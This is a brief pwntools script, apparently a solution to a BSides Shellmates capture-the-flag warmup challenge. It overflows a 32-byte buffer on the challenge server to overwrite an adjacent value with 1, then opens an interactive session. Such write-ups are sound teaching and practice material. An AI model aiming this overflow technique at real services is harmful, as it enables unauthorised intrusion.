from pwn import *

HOST = "warmup-baby-bof.challenges.bsides.shellmates.club"
PORT = 12002

context.arch = "amd64"
context.log_level = "info"

p = remote(HOST, PORT)

payload = b"A" * 32
payload += p32(1)

p.sendafter(b"Name: ", payload)

p.interactive()